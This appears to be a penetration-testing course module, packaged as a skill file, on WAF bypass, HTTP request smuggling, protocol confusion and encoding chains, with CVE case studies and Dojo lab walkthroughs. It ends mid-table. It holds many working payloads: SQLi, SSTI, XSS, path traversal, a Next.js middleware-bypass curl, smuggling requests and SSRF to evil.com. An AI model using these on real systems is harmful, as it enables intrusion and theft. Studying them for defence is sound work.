---
phase: "assess→exploit"
name: pt-waf-smuggling
description: WAF rule analysis and bypass plus HTTP request smuggling/desync: pipeline model, CRS scoring, bypass primitives, CL.TE/TE.CL/H2 techniques.
---

# pt-waf-smuggling — self-contained ARTEX topic skill

Source: ARTEX pentest references/waf-and-smuggling.md (inlined because worker sandboxes cannot read /app/skills).

# Advanced Web Application Bypass Techniques
## 📑 At a glance

| You'll leave this course able to… |
|---|
| Fingerprint and classify any production WAF |
| Recognise and exploit the **four offensive primitives** that underlie every WAF bypass |
| Identify HTTP request smuggling primitives using V/H probes |
| Recognise parser-disagreement bugs in HTTP/2, URL parsers, and middleware |
| Chain encodings across multiple parser layers to defeat signature WAFs |
| Map any 2025-2026 bypass research to a primitive you already know |

| Timing (90 min strict) | Time |
|---|---:|
| §0 Onboarding — the Dojo workbench | 2 min |
| §1 WAF Rule Analysis | 22 min |
| §2 HTTP Request Smuggling | 22 min |
| §3 Protocol Deviations | 22 min |
| §4 Advanced Encoding Chains | 22 min |
| **Total** | **90** |

## 🔖 How to read this document

| Marker | Meaning |
|---|---|
| 📖 | Theory — read first |
| 🔬 | Real CVE / bounty — proves the theory |
| 🎯 | Dojo lab with full walkthrough |
| 🧠 | Mental model — a way to remember |
| 🧑‍🏫 | Instructor-only note — hide from student handout |
| ⚠️ | Common mistake students make here |
| 💡 | Pro tip beyond the basics |
| 🪙 | Takeaway — the one thing to remember |

## 🧭 The course in one diagram

```mermaid
flowchart TB
  ROOT((This course<br/>= parser<br/>disagreement)) --> WAF[§1 WAF Rule Analysis<br/>parser #2 disagrees with parser #4]
  ROOT --> SMUG[§2 Request Smuggling<br/>front-end disagrees with back-end]
  ROOT --> PROTO[§3 Protocol Deviations<br/>spec disagrees with implementation]
  ROOT --> ENC[§4 Encoding Chains<br/>each parser decodes at a different layer]
  WAF & SMUG & PROTO & ENC --> WIN[✅ Bypass]
```

🪙 **One sentence to take away:** every technique in this course is a different *flavour* of the same bug — two components see the same bytes differently.

---

# §0 Onboarding (2 min)

➡️ Open **https://dojo-yeswehack.com/challenge/tutorial**

```mermaid
flowchart LR
  IN[**inputs**<br/>your attack surface] --> WAF[**waf** panel<br/>bytes WAF sees + verdict]
  WAF -->|allow| APP[**inspect** panel<br/>backend source code]
  WAF -->|block| BLOCK[❌]
  APP --> CODE[**code** panel<br/>runtime SQL / template / shell]
  CODE --> RES[**result** panel<br/>output / flag]
```

| Panel | When you read it |
|---|---|
| **info** | Starting the challenge |
| **inputs** | Choosing your attack surface |
| **inspect** | You need to know what code runs |
| **waf** | Your payload was blocked — see what the WAF saw |
| **code** | Payload passed — confirm what executed |
| **result** | Confirming the flag |

> ⚠️ Students try payloads blind without reading **inspect**. You'd never pentest a real app without source if you had it; on Dojo you do.

🪙 The Dojo workbench *is* the curriculum. Read all five panels on every attempt.

---

# §1 WAF Rule Analysis (22 min)

## 📖 1.1 Theory (9 min)

### 1.1.1 The HTTP processing pipeline

```mermaid
flowchart LR
  C[Client] -->|H2 / H3| CDN[Edge WAF<br/>Cloudflare / Akamai / Fastly<br/>Imperva / AWS / Azure]
  CDN -->|H1.1 downgrade| LB[Load balancer<br/>ALB / NGINX / HAProxy]
  LB --> RWAF[Reverse-proxy WAF<br/>ModSecurity / Coraza<br/>F5 ASM / FortiWeb]
  RWAF --> APP[Origin application]
  C -.->|direct via leaked<br/>origin IP| APP
```

**Every hop re-parses the request. Every parser may disagree with the next. That disagreement is the entire attack surface of this course.**

### 1.1.2 🧠 Mental model — "The translator's game"

A request travels through five interpreters who speak slightly different dialects of HTTP. Each translates what they think the request says before passing it on. **WAF bypass = finding a sentence where translator #2 and translator #4 disagree.**

This single model covers all four modules.

### 1.1.3 RFC essentials

| RFC | Subject | Why you care offensively |
|---|---|---|
| **RFC 9110** | HTTP Semantics | Defines `Host`, `Content-Length`, `Transfer-Encoding`, `Expect` |
| **RFC 9112** | HTTP/1.1 syntax | Chunked encoding, request line, **obsolete line folding (§5.2)** |
| **RFC 9113** | HTTP/2 | Binary framing, CONTINUATION frames, stream lifecycle |
| **RFC 3986** | URI syntax | `parse_url` and `urljoin` get this wrong constantly |
| **RFC 9112 §6.1** | *"MUST NOT send Content-Length with Transfer-Encoding"* | If sender does anyway → desync |

> 💡 **RFC 9112 §5.2** — "obsolete line folding" — is the actual technical root cause of CVE-2025-32094 (Akamai). The RFC marks line folding as deprecated but does not prohibit parsers from accepting it; different Akamai servers chose differently.

### 1.1.4 OWASP CRS v4 — anomaly scoring

GA: 14 February 2024. As of May 2026: current is **4.26.0**, first LTS is **4.25.0**. CRS 3.3.x reaches EOL Q3 2026.

```mermaid
flowchart TB
  REQ[Request] --> RULES[Rules fire by paranoia level]
  RULES -->|CRITICAL +5| S[Anomaly score]
  RULES -->|ERROR +4| S
  RULES -->|WARNING +3| S
  RULES -->|NOTICE +2| S
  S --> T{Score >= 5?}
  T -->|yes| BLOCK[❌ 403]
  T -->|no| ALLOW[✅ Forward]
```

Default block: **5 inbound, 4 outbound**. Paranoia levels 1-4 raise sensitivity and false-positive rate together.

**Anatomy of rule 942100 (libinjection SQLi):**

```apache
SecRule ARGS|ARGS_NAMES|REQUEST_COOKIES|... "@detectSQLi" \
    "id:942100, phase:2, block, capture,\
    t:none,t:urlDecodeUni,\
    severity:'CRITICAL'"
```

`t:none,t:urlDecodeUni` = **transformation pipeline before inspection.** If the backend transforms differently from this pipeline, we win. *This is the entire course thesis in one line.*

> 💡 `t:none` doesn't mean "no transformation" — it means "discard transformations set earlier in the chain". `t:urlDecodeUni` still runs.

### 1.1.5 The four offensive primitives (Dojo taxonomy)

```mermaid
flowchart TB
  P[Payload]
  P --> P1[① **Filter Collision**<br/>backend silently removes chars]
  P --> P2[② **Transformation**<br/>backend re-encodes characters]
  P --> P3[③ **Exclude Spaces**<br/>backend tolerates alt delimiters]
  P --> P4[④ **Encoding**<br/>backend decodes nested encodings]
  P1 & P2 & P3 & P4 --> WIN[✅ Bypass]
```

| Primitive | Core idea | Real-world echo |
|---|---|---|
| ① Filter Collision | WAF sees `O"R`, backend strips `"` → `OR` | Vendor strips `"` to "fix" XSS → creates SQLi |
| ② Transformation | WAF sees `\x7B\x7B`, backend decodes to `{{` | Expect-based 0.CL desync (same idea, HTTP layer) |
| ③ Exclude Spaces | WAF requires `\s+`, backend accepts `/**/` | `cat${IFS}/etc/passwd` RCE |
| ④ Encoding | WAF inspects raw, backend double-decodes | `..%252f..%252f/etc/passwd` LFI |

🪙 **Every "novel" bypass is one of these four wearing different clothes.** When stuck, classify first.

### 1.1.6 Architectural bypass — go around the WAF

The most reliable WAF bypass is direct origin access. **Zafran's BreakingWAF disclosure** (December 2024): 140,000+ domains behind major CDN/WAFs reachable directly — including chase.com, Visa, Intel, UnitedHealth. *40% of Fortune 100 and 20% of Fortune 1000.*

```bash
# 1. Cert-transparency
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq -r '.[].name_value' | sort -u

# 2. ASN check — drop CDN-owned IPs
# 3. Validate by spoofing Host
curl -kv --resolve target.com:443:<candidate_ip> https://target.com/
```

🪙 If you can find the origin, you skip 90% of bypass work. **Always look first.**

## 🔬 1.2 Cases (6 min)

### Case 1 — JSON-based SQLi (Claroty Team82, Dec 2022)

AWS WAF, Cloudflare, F5 BIG-IP, Imperva, and Palo Alto all failed to parse JSON-in-SQL. PostgreSQL/MySQL/MSSQL/SQLite support JSON natively.

```sql
-- Blocked
' OR 1=1 --

-- Bypassed all five vendors
'|| (SELECT '' FROM users WHERE name=:'admin')::jsonb @> '{}' --
```

Now in sqlmap as `--tamper=jsonbypass`.

### Case 2 — CVE-2024-1019: libModSecurity 3.0.0-3.0.11 (CVSS 8.6)

ModSec v3 URL-decoded `?` *before* splitting path/query. Path the rules inspected ≠ path the backend served. Fixed in 3.0.12.

```http
GET /vulnpath%3F/../../etc/passwd HTTP/1.1
```

### Case 3 — Zafran BreakingWAF (Dec 2024)

140k+ origin IPs exposed. Fix: mTLS or shared-secret headers between CDN and origin. No vendor pays bounty for this class because it's "the customer's misconfiguration" — but the technique opens far bigger doors.

### Case 4 — `nowafpls` body padding (Assetnote)

WAFs inspect only the first N KB of the body for performance:

| WAF | Limit |
|---|---:|
| AWS WAF (ALB) | 8 KB |
| AWS WAF (CloudFront / API GW) | 64 KB |
| Azure App Gateway | 128 KB |
| Cloudflare Enterprise | 128 KB |

```http
POST /api/search HTTP/1.1
Content-Length: 65600

{"junk":"AAAA…(65000 A's)…","query":"' UNION SELECT password FROM users-- -"}
```

### Case 5 — Filter Collision in the wild (Brumens, NahamCon 2024)

Vendor stripped `"` to "fix" XSS. Attackers re-introduced `"` mid-keyword in adjacent SQLi: `SEL"ECT * FR"OM users`.

🪙 **Removing characters from input is almost always wrong.** Reject or encode — never silently strip.

### Case 6 — CVE-2025-29927: Next.js middleware bypass (CVSS 9.1)

Disclosed 21 March 2025. Internal `x-middleware-subrequest` header trusted from external requests. Patched: 15.2.3, 14.2.25, 13.5.9, 12.3.5.

```bash
# Pre-15.x
curl -H "x-middleware-subrequest: middleware" https://target/admin

# 15.x (defeat MAX_RECURSION_DEPTH=5)
curl -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware" https://target/admin
```

Nuclei template within 48h of disclosure; mass scanning began the same week.

## 🎯 1.3 Hands-on Lab — Dojo (7 min)

### Lab 1.1 — Filter Collision

🔗 https://dojo-yeswehack.com/challenge/play/653999fd-8330-4993-86aa-c18343210a89
📚 https://dojo-yeswehack.com/learn/waf-bypass/filter-collision

1. **inspect** → locate `re.sub('"', '', user_input)` or equivalent
2. Probe: `te"st` → reflects as `test` ✅ filter confirmed
3. Clean `' OR 1=1 --` → blocked ❌
4. Insert `"` mid-keyword: `' UNI"ON SEL"ECT flag, NULL FR"OM flag --` ✅

### Lab 1.2 — Transformation

🔗 https://dojo-yeswehack.com/challenge/play/cf661322-d237-47ad-a8ec-2650aa880b47
📚 https://dojo-yeswehack.com/learn/waf-bypass/transformation

1. **inspect** → `decode("unicode_escape")` then `Template(name).render()`
2. Decoded target: `{{7*7}}` (Jinja2 SSTI)
3. Encode for WAF blindness: `\x7B\x7B7*7\x7D\x7D` ✅
4. Escalate: `\x7B\x7B''.__class__.__mro__[2].__subclasses__()[40]('/flag').read()\x7D\x7D`

**Variant encodings:**

| Encoding | Payload |
|---|---|
| Hex escape | `\x7B\x7B7*7\x7D\x7D` |
| HTML entity | `&#x7B;&#x7B;7*7&#x7D;&#x7D;` |
| URL | `%7B%7B7*7%7D%7D` |
| Double URL | `%257B%257B7*7%257D%257D` |
| Unicode escape | `\u007B\u007B7*7\u007D\u007D` |

### Lab 1.3 — Exclude Spaces

🔗 https://dojo-yeswehack.com/challenge/play/c3aff530-31c9-469d-86dc-547f6195beef
📚 https://dojo-yeswehack.com/learn/waf-bypass/exclude-spaces

| # | Payload | Trick |
|---|---|---|
| 1 | `'/**/UNION/**/SELECT/**/flag/**/FROM/**/flag--` | SQL comments |
| 2 | `'%09UNION%09SELECT%09flag%09FROM%09flag--` | TAB (0x09) |
| 3 | `'+UNION+SELECT+flag+FROM+flag--` | `+` = space in form encoding |
| 4 | `'(UNION)(SELECT(flag)FROM(flag))--` | parens replace spaces |

Same primitive in other contexts: XSS `<svg/onload=alert(1)>`, RCE `cat${IFS}/etc/passwd` or `{cat,/etc/passwd}`.

### Lab 1.4 — Encoding

🔗 https://dojo-yeswehack.com/challenge/play/2bd9b12a-bf98-4252-82e9-9d6156a2c6c8
📚 https://dojo-yeswehack.com/learn/waf-bypass/encoding

1. Naïve `<img src=x onerror=alert(1)>` blocked ❌
2. Faux self-close: `<img/src="x"/>onerror=alert(1)` ✅
3. Numeric entity: `<img src=x onerror=&#97;lert(1)>`

> 🧑‍🏫 **Module 1 checkpoint:** every student should be able to name the four primitives without looking. If they can't, replay Labs 1.1-1.4 before moving on.

### Module 1 — exam questions

1. PL3 vs PL4 in CRS v4 — what's the trade-off?
2. Why is removing characters from input almost always wrong?
3. What does the transformation chain `t:none,t:urlDecodeUni` actually do?
4. Target is Cloudflare-fronted. What's your first step *before* you craft a payload?

---

# §2 HTTP Request Smuggling (22 min)

> 🧑‍🏫 Smuggling needs a real proxy↔backend chain; Dojo is a single sandbox. So Module 2 is *theory + cases* heavy. The lab is a concept drill on Dojo's Transformation challenge — same primitive at a different layer.

## 📖 2.1 Theory (10 min)

### 2.1.1 The four message-length signals

```mermaid
flowchart LR
  H2[HTTP/2<br/>binary frame length] -->|downgrade| H1
  H1[HTTP/1.1] --> CL[CL: Content-Length]
  H1 --> TE[TE: Transfer-Encoding: chunked]
  H1 --> ZERO[implicit zero<br/>no CL, no TE]
```

**12 desync classes** when these signals disagree across a hop: `CL.TE`, `TE.CL`, `TE.TE`, `CL.0`, `0.CL`, `H2.CL`, `H2.TE`, `H2.0`, `TE.0`, `0.TE`, `0.0`, plus connection-state attacks.

### 2.1.2 🧠 Mental model — "The shared mailbox"

Keep-alive TCP = shared mailbox between FE and BE. If they disagree where one letter ends and the next begins, **half of your letter sticks to the next person's** — and that person is a stranger.

That's smuggling. That's it.

### 2.1.3 Classic CL.TE — the 60-second refresher

```http
POST / HTTP/1.1
Host: vuln.example
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

FE uses CL=13 → forwards all 13 bytes. BE uses TE=chunked → stops at `0\r\n\r\n` → `SMUGGLED` sits in socket buffer → prefixed onto next request.

```mermaid
sequenceDiagram
  participant A as Attacker
  participant FE as Front-end (CL)
  participant BE as Back-end (TE)
  participant V as Victim
  A->>FE: POST / CL:13 TE:chunked<br/>0\r\n\r\nSMUGGLED
  FE->>BE: forwards 13 bytes
  BE-->>FE: 200 (chunk processed)
  Note over BE: SMUGGLED in socket
  V->>FE: GET /home (legit)
  FE->>BE: GET /home
  Note over BE: prepends → SMUGGLEDGET /home → 400/poison
```

### 2.1.4 Impact ladder

```mermaid
flowchart LR
  S[Successful<br/>smuggle] --> A[Auth bypass]
  S --> B[Cache poisoning]
  S --> C[Response queue poisoning<br/>victim hijack]
  S --> D[Internal endpoint access]
  S --> E[SSRF to internal services]
  S --> F[Credential theft]
```

### 2.1.5 The 2024-2026 primitives

| Primitive | Mechanism | Disclosure |
|---|---|---|
| **CL.0** | BE ignores CL, treats body as next request | PortSwigger 2022, refined 2024 |
| **0.CL** | FE treats as implicit-zero, BE uses CL | Kettle 2025 (BH USA / DEF CON 33) |
| **Expect-based 0.CL** | `Expect:` header + obsolete line folding | CVE-2025-32094 (Akamai) |
| **TE.0** | FE strips TE; BE serves the body | Google Cloud LB 2024 |
| **Funky Chunks** | bare semicolon + lone LF in chunk extension | Bonde Weikop, 18 Jun 2025 |
| **Connection-state** | poison a shared keep-alive once | various |

> 💡 **CVE-2025-32094 — the precise trigger:** an HTTP/1.x **OPTIONS** request, with an `Expect: 100-continue` header expressed using **obsolete line folding** (the deprecated RFC 9112 §5.2 feature where a header spans two lines via leading whitespace). Two Akamai servers in the path interpreted the OPTIONS body differently → request smuggling.

```http
OPTIONS / HTTP/1.1
Host: victim.akamai-fronted.com
Expect: 
 100-continue                ← LWS continuation line (RFC 9112 §5.2)
Content-Length: 39

GET /letter-picker HTTP/1.1
Host: x
```

### 2.1.6 Detection — V/H primitive probing

Kettle's 2025 approach: don't probe for full desyncs (WAFs block the timeout signal). Instead probe for **parser discrepancies** with two near-identical requests.

| Probe | Header arrangement | BE reads | Indicates |
|---|---|---|---|
| **V** (visible) | obfuscated header e.g. `Xost:` | BE uses it | response ≠ baseline |
| **H** (hidden) | normal `Host:` header | FE consumes it | response = baseline |

```mermaid
sequenceDiagram
  participant A as Attacker
  participant FE
  participant BE
  Note over A,BE: Probe V — obfuscated
  A->>FE: GET / Xost: target
  FE->>BE: GET / Xost: target
  BE-->>FE: 503 (BE keyed by Xost)
  Note over A,BE: Probe H — normal
  A->>FE: GET / Host: target Xost: target
  FE->>BE: GET / Host: target Xost: target
  BE-->>FE: 200 (BE keyed by Host)
  Note over A: V ≠ H → primitive exists
```

This is the **only** detection method that survives modern WAFs blocking timeout-based detection.

### 2.1.7 The "HTTP/2 reset family" — Rapid Reset → MadeYouReset

A separate but adjacent class — **denial of service** via stream-state mismatch:

| CVE | Year | How it works |
|---|---|---|
| **CVE-2023-44487** Rapid Reset | 2023 | Client opens streams then sends RST_STREAM; backend keeps processing. **398M rps DDoS** at Google Cloud. |
| **CVE-2024-27316** | 2024 | Apache CONTINUATION flood — frames without END_HEADERS exhaust memory |
| **CVE-2025-8671** MadeYouReset | Aug 2025 | Client sends *malformed* control frames (e.g. WINDOW_UPDATE with size 0) → server *initiates* the reset → server-side reset isn't counted against the abuse limit → unlimited concurrent streams. Tomcat, Netty, Jetty, Undertow, F5, Fastly. |

🪙 Rapid Reset was patched by counting client resets. MadeYouReset evades it by tricking the *server* into resetting. Same idea, one level deeper.

🪙 **Universal takeaway:** smuggling = parser disagreement. Reset attacks = state-machine disagreement. Both are "two components see the same input differently".

## 🔬 2.2 Cases — bounty hall of fame (8 min)

### Case 1 — Akamai Expect 0.CL: **CVE-2025-32094** — $9,000 + $221,000 follow-on

Single header `Expect: 100-continue` with obsolete line folding desynchronised Akamai's edge. James Kettle, BH USA 2025. 65 days from report to full fix. After Kettle's public talk, 74 other hunters collected **$221,000** in two weeks across Akamai customers.

### Case 2 — Cloudflare internal H2.0 desync — 24M sites

H2.0 desync internal to Cloudflare's fleet → cross-tenant cache-poisoning of a JS file → persistent takeover across third-party domains including some banks.

> *"This finding exposed over 24,000,000 websites to complete site takeover!"* — Kettle

### Case 3 — GitLab h1.sec attachment hijacking — $7,000

HackerOne-managed GitLab attachment host. `Expect: y 100-continue` → 0.CL.

> *"27,000 requests later we got access to someone else's vulnerability report video"*

### Case 4 — Netlify CL.0 — **$0** (out of scope)

Same primitive. Netlify: *"Websites utilizing Netlify are out of scope."* The same `Expect:` header that paid $9k against Akamai paid $0 here.

🪙 **Always read scope first.**

### Case 5 — Apache mod_ssl TLS-upgrade desync — CVE-2025-49812

> *"In some mod_ssl configurations on Apache HTTP Server through 2.4.63, an HTTP desynchronisation attack allows a man-in-the-middle attacker to hijack an HTTP session via a TLS upgrade. […] Upgrade to 2.4.64, which removes support for TLS upgrade."*

Disclosed by Ruhr University Bochum + Paderborn, July 2025.

### Case 6 — ASP.NET Kestrel: **CVE-2025-55315** — $10,000, CVSS 9.9

Highest-ever Microsoft severity for ASP.NET Core. Discovered by Siddhant Kalgutkar (Praetorian). Funky-Chunks variant — bare semicolon + lone LF in chunk extensions. Patched 14 October 2025.

```http
POST /endpoint HTTP/1.1
Transfer-Encoding: chunked

2;\n        ← VULN: bare semicolon + lone LF
XX
0\r\n
\r\n
GET /smuggled HTTP/1.1
```

### Case 7 — MadeYouReset: **CVE-2025-8671**, August 2025

Tel Aviv University + Imperva. Affects Apache Tomcat (CVE-2025-48989), Netty, Jetty (CVE-2025-5115), Undertow (CVE-2025-9784), F5, Fastly, Varnish. Server-side reset bypasses Rapid-Reset mitigations. Mass-DDoS class.

### Case 8 — h2cSmuggler vs Azure / Cloudflare Access (Bishop Fox)

HTTP/1.1 → h2c upgrade tunnels past WAF + auth. Top web hacking technique of 2020 — still exploitable in 2026 against Azure App Gateway and Cloudflare Access.

```bash
python3 h2csmuggler.py -x https://edge.target.com -X POST \
  -H 'Content-Type: application/json' -d '{"x":1}' \
  https://edge.target.com/internal/admin
```

### Bounty scoreboard

| Target | Vector | Bounty |
|---|---|---:|
| Akamai (CVE-2025-32094) | Expect + line folding | $9,000 |
| Akamai follow-on (74 hunters) | various | $221,000 |
| GitLab h1.sec | Expect 0.CL | $7,000 |
| LastPass | Expect 0.CL | $5,000 |
| Netlify | CL.0 | $0 (OOS) |
| ASP.NET Kestrel | Funky Chunks | $10,000 |
| Cloudflare | H2.0 internal | undisclosed |
| **Kettle research total** | | **$350,000+** |

## 🎯 2.3 Hands-on — Dojo parser-mindset drill (4 min)

### Lab 2.1 — Re-solve Transformation with smuggling eyes

🔗 https://dojo-yeswehack.com/challenge/play/cf661322-d237-47ad-a8ec-2650aa880b47

For every payload you craft, write down:

1. *What does the **inspector** (WAF / front-end) see?*
2. *What does the **consumer** (backend) see?*
3. *Where does the disagreement happen?*

These are exactly the three questions you ask while smuggling.

| Layer | Dojo (Transformation) | HTTP smuggling (0.CL) |
|---|---|---|
| Inspector sees | `\x7B\x7B…` | `Content-Length: 0` |
| Consumer sees | `{{…}}` | `Content-Length: 39` |
| Result | template executes | smuggled request |

**Same primitive at different layers.**

> 🧑‍🏫 **Pedagogical claim:** if a student can't solve Dojo's Transformation lab unaided in under 90 seconds, they will not detect 0.CL in a real target. Send them back to Lab 2.1 before progressing.

### Real-world tooling (for authorised targets only)

| Tool | Use |
|---|---|
| **HTTP Request Smuggler v3.0** (Burp BApp) | V/H primitive probes — current best-of-breed |
| `smuggler.py` (defparam) | Classic timeout-based CL/TE detection |
| `h2cSmuggler` (Bishop Fox) | h2c upgrade smuggling |
| `http-garden` (Narf Industries) | Differential fuzzer — find new parser bugs |

### Module 2 — exam questions

1. Walk through the FE/BE state machine of CVE-2025-32094. What two RFC 9112 features combine to trigger it?
2. Why did the same `Expect:` header pay $9k against Akamai and $0 against Netlify?
3. Draw the V/H probe sequence. What status-code pattern confirms a primitive?
4. How does MadeYouReset evade the Rapid Reset mitigation?

---

# §3 Protocol Deviations & Confusion (22 min)

## 📖 3.1 Theory (9 min)

### 3.1.1 🧠 Mental model — "The RFC has loopholes"

RFCs describe what *should* happen. Implementations vary in what they *do*. **Protocol-deviation bugs are the gap between the spec and the implementation, exploited.**

### 3.1.2 Taxonomy

```mermaid
mindmap
  root((Protocol<br/>Deviations))
    Method confusion
      GET with body
      POST with no body
      PROPFIND DEBUG TRACE
      X-HTTP-Method-Override
    Version mixing
      H1 to H2 downgrade
      h2c upgrade
      H3 fallback
    Host and routing
      Host header injection
      X-Forwarded-Host
      X-Original-URL
      Absolute-URI request line
    Parser confusion
      Apache mod_rewrite
      URL parsers parse_url urljoin
      Path normalisation
    HTTP 2 specific
      Pseudo-header injection
      CONTINUATION flood
      MadeYouReset
```

### 3.1.3 Method confusion

A nginx misconfiguration that recurs constantly:

```nginx
location /admin {
    limit_except GET {
        deny all;
    }
}
```

*Looks like:* "deny everyone except GET" — *actually means:* "rules apply only to GET; everything else is allowed". Send `POST /admin` to bypass.

| Verb / header | Common gotcha |
|---|---|
| `POST` / `PUT` / `DELETE` / `PATCH` | ACL filters GET only |
| `PROPFIND` | WebDAV → directory listing |
| `X-HTTP-Method-Override: DELETE` | Older Symfony/Rails honour this |
| Unknown verb (e.g. `XYZZY`) | Many WAFs only inspect GET/POST/HEAD |

### 3.1.4 Orange Tsai's Apache Confusion Attacks (Black Hat USA 2024)

Three classes, nine CVEs, 30+ case studies.

```mermaid
flowchart LR
  REQ[Request] --> R[mod_rewrite]
  R -->|sets r->filename| F[Filename]
  F -->|used as URL by<br/>ACL module| ACL[Auth check]
  F -->|used as FS path by<br/>file module| FS[file serve]
  ACL -.disagree.- FS
```

| Class | Root cause | Key CVE | Impact |
|---|---|---|---|
| **Filename Confusion** | `r->filename` used as URL & FS path; `?` truncates | **CVE-2024-38475** (CVSS 9.1) | ACL bypass, source disclosure, RCE |
| **DocumentRoot Confusion** | RewriteRule tries relative & absolute | CVE-2024-38476 | Jailbreak to `/` via `/usr/share` |
| **Handler Confusion** | `r->content_type` ambiguous | CVE-2024-38477 | XSS upload → RCE via image-as-PHP |

CVE-2024-38475 actively exploited against SonicWall SMA100 (chained by watchTowr Labs). **CISA KEV listed 1 May 2025.**

```apache
RewriteRule "^/user/(.*)$" "$1/profile"
```

```http
GET /user/etc/passwd? HTTP/1.1     # ? truncates the post-rewrite filename
```

### 3.1.5 The "internal trust header" pattern — CVE-2025-29927 and friends

```mermaid
sequenceDiagram
  participant A as Attacker
  participant E as Edge
  participant M as Middleware (auth)
  participant H as Handler
  A->>E: GET /admin<br/>x-middleware-subrequest: middleware
  E->>M: forwarded with header
  M->>M: "internal call → skip" 🟢
  M->>H: GET /admin
  H-->>A: 200 admin content
```

The Next.js CVE is one example of a **pattern**: an internal header trusted from outside.

| Header | Framework | What it does |
|---|---|---|
| `x-middleware-subrequest` | Next.js (CVE-2025-29927) | Skips middleware |
| `X-Forwarded-User` | Some auth proxies | Sets authenticated user |
| `X-Cluster-Client-IP` | Various | Override client IP |
| `X-Internal-Auth` | Custom apps | Trust marker |

> 💡 **Audit pattern:** in any framework you assess, grep the code for headers starting with `x-` that the application reads. Then check whether the edge strips them.

### 3.1.6 URL parser quirks — the Dojo sweet spot

The same logical operation, different parsers, different bugs.

**PHP `parse_url`:**
```php
parse_url("http://x:000443/")   // returns FALSE — leading-zero port
```

**Python `urllib.parse.urljoin`:**
```python
urljoin("https://api.internal.local/v1/", "//evil.com/")
# → 'https://evil.com/'   ← scheme-relative override
```

**Python `os.path.join`:**
```python
os.path.join("/safe/", "/etc/passwd")
# → '/etc/passwd'   ← absolute component drops earlier
```

🪙 Grep target code for `parse_url`, `urljoin`, `URL(`, `os.path.join`. They are **parser-disagreement primitives** — every appearance is worth investigating.

### 3.1.7 Host header attacks

| Header | Result |
|---|---|
| `X-Forwarded-Host: evil.com` | poisoned password-reset email → ATO |
| `X-Original-URL: /admin` | IIS / older Symfony path-ACL bypass |
| `X-Rewrite-URL: /admin` | mod_proxy path bypass |
| `Host: a\r\nHost: b` | duplicate-Host parser confusion |

## 🔬 3.2 Cases (6 min)

### Case 1 — Orange Tsai single-`?` auth bypass

mod_rewrite generates `/protected/admin.php`. A trailing `?` truncates the post-rewrite filename. ACL module sees `/admin.php`; handler sees full path. One character → full bypass.

### Case 2 — XSS-to-RCE via Handler Confusion (Orange Tsai)

Attacker uploads `image.gif` containing embedded PHP. Handler Confusion routes the image through the PHP handler. **Full RCE from an image upload.**

### Case 3 — h2c smuggling vs Azure App Gateway (Assetnote)

Azure forwarded `Upgrade: h2c`. After the upgrade, multiplexed requests bypassed Azure WAF entirely. **Global WAF bypass condition.** GCP not vulnerable; Microsoft and Cloudflare Access both were.

### Case 4 — SonicWall SMA chain — CVE-2024-38475 + CVE-2023-44221 (watchTowr Labs)

Pre-auth file read via mod_rewrite confusion → Range-byte reads of `temp.db` → extract admin session token. Then post-auth CVE-2023-44221 for full RCE. **CISA KEV.**

### Case 5 — Next.js mass exploitation

Within 48 hours of CVE-2025-29927 disclosure, ProjectDiscovery published a Nuclei template; mass scanning began the same week. Vercel-hosted apps escaped — edge stripped the header.

### Case 6 — CONTINUATION Flood (Bartek Nowotarski, CERT/CC Jan 2024)

Stream CONTINUATION frames without `END_HEADERS` to exhaust server memory or CPU. Many WAFs don't enforce H2 frame limits → DoS at very low bandwidth.

## 🎯 3.3 Hands-on Lab — Dojo (7 min)

### Lab 3.1 — `parse_url`

🔗 https://dojo-yeswehack.com/challenge/play/dff46b4f-6c70-4067-9540-1a35f74a5eb2
📚 https://dojo-yeswehack.com/learn/unknown-syntax/parse_url

1. **inspect**:
   ```php
   $u = parse_url($url);
   if ($u === false) { admin_panel(); }   // ← bug
   else { check_acl($u); }
   ```
2. Force `parse_url` to return `false` → reach `admin_panel()`
3. Payload: `http://example.com:000443/`

**Other false-triggers:**
| Payload | Why false |
|---|---|
| `http://example.com:000443/` | leading-zero port |
| `http://[::1` | unclosed IPv6 bracket |
| `http\x00://x` | NUL in scheme |
| `///` | empty everything |

### Lab 3.2 — `urljoin`

🔗 https://dojo-yeswehack.com/challenge/play/8d7e9b0d-3e0b-4f45-b3b9-679616e10feb
📚 https://dojo-yeswehack.com/learn/python-pitfalls/urljoin

1. **inspect**: `target = urljoin("https://api.internal.local/v1/", user_input)`
2. Payload ladder:

   | # | Payload | Result |
   |---|---|---|
   | 1 | `report` | `https://api.internal.local/v1/report` (safe) |
   | 2 | `//evil.com/x` | `https://evil.com/x` (scheme-relative) |
   | 3 | `https://evil.com/x` | `https://evil.com/x` (absolute) |
   | 4 | `http://evil.com#@api.internal.local/` | fragment-host confusion |

3. Set up a listener (RequestBin / Burp Collaborator)
4. ✅ SSRF

### Lab 3.3 — Path Traversal module

📚 https://dojo-yeswehack.com/learn/vulnerabilities/path-traversal

Apply, in order, until one wins:

| Encoding | Wins when |
|---|---|
| `../etc/passwd` | naïve filter |
| `..%2fetc%2fpasswd` | single-decode |
| `..%252fetc%252fpasswd` | double-decode |
| `..;/etc/passwd` | Java / Tomcat |
| `..%c0%afetc/passwd` | overlong UTF-8 (classic IIS) |
| `....//etc/passwd` | naive `..` stripping |

### Module 3 — exam questions

1. Why does `?` after a URL break Apache mod_rewrite? Reference Filename Confusion.
2. What does Next.js's `x-middleware-subrequest` normally do, and why was trusting it from outside fatal?
3. Construct a `urljoin` SSRF payload targeting AWS IMDS at `169.254.169.254`.
4. Explain the nginx `limit_except` gotcha in one sentence.

---

# §4 Advanced Encoding Chains (22 min)

## 📖 4.1 Theory (9 min)

### 4.1.1 🧠 Mental model — "Pass the parcel"

Each parser is a layer of wrapping; each removes its own. **If the security check happens before all layers are removed, the dangerous content is still wrapped — invisible.**

### 4.1.2 The pipeline

```mermaid
flowchart LR
  P[Payload] --> E1[Layer 1<br/>URL encode]
  E1 --> E2[Layer 2<br/>Unicode best-fit<br/>or HTML entity]
  E2 --> E3[Layer 3<br/>Charset switch<br/>UTF-7]
  E3 --> WAF{WAF sees<br/>wrapped form}
  WAF -->|forward| L1[App removes layer 3]
  L1 --> L2[App removes layer 2]
  L2 --> L3[App removes layer 1]
  L3 --> EXEC[✅ Original payload executes]
```

### 4.1.3 Why each encoding works

| Encoding | WAF misses because… | App decodes because… |
|---|---|---|
| URL `%XX` | WAF skips decode (perf) | Web framework decodes input |
